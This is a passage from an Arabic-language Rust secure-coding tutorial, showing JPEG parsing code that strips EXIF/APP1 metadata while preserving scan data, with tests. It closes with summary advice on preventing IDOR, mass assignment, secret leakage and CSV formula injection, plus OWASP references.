    while i < data.len() {
        if data[i] != 0xFF {
            i += 1;
            continue;
        }
        let ff_start = i;
        while i < data.len() && data[i] == 0xFF { i += 1; }
        let next = *data.get(i).ok_or("truncated scan data")?;
        if next == 0x00 || (0xD0..=0xD7).contains(&next) {
            i += 1;
            continue;
        }
        return Ok(ff_start);
    }
    Err("missing marker after SOS")
}

let scan = [0x12, 0xFF, 0x00, 0x34, 0xFF, 0xD0, 0x56, 0xFF, 0xFF, 0xD9];
assert_eq!(scan_entropy_data(&scan, 0), Ok(7));
assert!(scan_entropy_data(&[0x12, 0xFF], 0).is_err());
println!("SOS entropy scanner verified");
// SOS entropy scanner verified
```

ثانيًا، نبني مُجرّد **`strip_jpeg_app1_segments`** الذي يسقط مقاطع `APP1/EXIF` (`0xE1`) ويحافظ على مقاطع الصورة وبيانات `SOS` مع رفض أي بايتات زائدة بعد `EOI` (`0xD9`):

```rust
fn strip_jpeg_app1_segments(data: &[u8]) -> Result<Vec<u8>, &'static str> {
    if data.len() < 4 || &data[..2] != [0xFF, 0xD8] { return Err("not a JPEG"); }
    let (mut out, mut pos) = (vec![0xFF, 0xD8], 2usize);
    while pos < data.len() {
        let start = pos;
        if data[pos] != 0xFF { return Err("corrupt marker"); }
        while pos < data.len() && data[pos] == 0xFF { pos += 1; }
        let marker = *data.get(pos).ok_or("truncated marker")?;
        pos += 1;
        if marker == 0x00 || marker == 0xD8 { return Err("invalid marker"); }
        if marker == 0xD9 {
            if pos != data.len() { return Err("trailing bytes after EOI"); }
            out.extend_from_slice(&data[start..pos]);
            return Ok(out);
        }
        if marker == 0x01 || (0xD0..=0xD7).contains(&marker) {
            out.extend_from_slice(&data[start..pos]);
            continue;
        }
        if pos + 2 > data.len() { return Err("truncated segment"); }
        let len = usize::from(u16::from_be_bytes([data[pos], data[pos + 1]]));
        let end = pos.checked_add(len).ok_or("length overflow")?;
        if len < 2 || end > data.len() { return Err("corrupt segment length"); }
        if marker == 0xDA {
            let mut i = end;
            let next_pos = loop {
                if i >= data.len() { return Err("missing marker after SOS"); }
                if data[i] != 0xFF {
                    i += 1;
                    continue;
                }
                let ff = i;
                while i < data.len() && data[i] == 0xFF { i += 1; }
                let next = *data.get(i).ok_or("truncated scan data")?;
                if next == 0x00 || (0xD0..=0xD7).contains(&next) {
                    i += 1;
                    continue;
                }
                break ff;
            };
            out.extend_from_slice(&data[start..next_pos]);
            pos = next_pos;
            continue;
        }
        if marker != 0xE1 { out.extend_from_slice(&data[start..end]); }
        pos = end;
    }
    Err("missing EOI")
}
let real_jpeg = [
    0xFF, 0xD8, 0xFF, 0xE1, 0x00, 0x0A, b'E', b'x', b'i', b'f', 0, 0, b'G', b'P',
    0xFF, 0xDA, 0x00, 0x04, 0x01, 0x00, 0x12, 0xFF, 0x00, 0x34, 0xFF, 0xD0, 0x56, 0xFF, 0xFF, 0xD9,
];
assert_eq!(strip_jpeg_app1_segments(&real_jpeg).unwrap(), [&real_jpeg[..2], &real_jpeg[14..]].concat());
assert!(strip_jpeg_app1_segments(&[0xFF, 0xD8, 0xFF, 0xD9, b'X']).is_err());
println!("EXIF APP1 stripper with SOS & RST verified");
// EXIF APP1 stripper with SOS & RST verified
```

</details>

---

- اربط كل استعلام وكل عملية حساسة بـ **`tenant_id` و`user_id` المستخرَجين من الجلسة الموثَّقة (`Actor`)** لا من جسم الطلب، وفعل **RLS** كخط دفاع ثانٍ لمنع `IDOR`/`BOLA` وتسريب بيانات المنظمات.
- افصل **DTOs** الطلبات والاستجابات بـ **`#[serde(deny_unknown_fields)]`** وأنواع نطاق مقيدة (`NonZeroU64`, `PageLimit`) لمنع **Mass Assignment** وثغرات منطق العمل وكشف جميع المستخدمين.
- غلّف كل سرّ في **`Redacted<T>`** يحجب القيمة في `Debug`/`Display`، اعزل ملفات الويب العامة عن `.env` و`/.git/` والنسخ الاحتياطية، عقّم خلايا `CSV` ضد حقن الصيغ، وجرّد بيانات `EXIF/GPS` عند رفع الصور.

**المصادر:** [OWASP Authorization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html)، [OWASP IDOR Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html)، [PortSwigger Access Control & Business Logic Labs](https://portswigger.net/web-security/access-control)، [Serde Container Attributes (`deny_unknown_fields`)](https://serde.rs/container-attrs.html)، [`docs.rs/secrecy`](https://docs.rs/secrecy/)، [`docs.rs/csv` (RFC 4180)](https://docs.rs/csv/)، [`docs.rs/cap-std` (Capability-Based FS)](https://docs.rs/cap-std/) | **السابق:** [6.1ج استرداد الحسابات والهوية المؤسسية (`Account Recovery`, `ActionTicket<K>` & `Enterprise M2M`)](01c-account-recovery-and-enterprise-identity.md) | **التالي:** [6.3 تزوير الطلبات عبر المواقع والدفاع متعدد الطبقات (`Deep CSRF`, `Clickjacking`, `CORS` & `CSWSH`)](03-csrf-clickjacking-cors-and-cswsh.md) | **الدليل:** [دليل المستوى](./README.md)
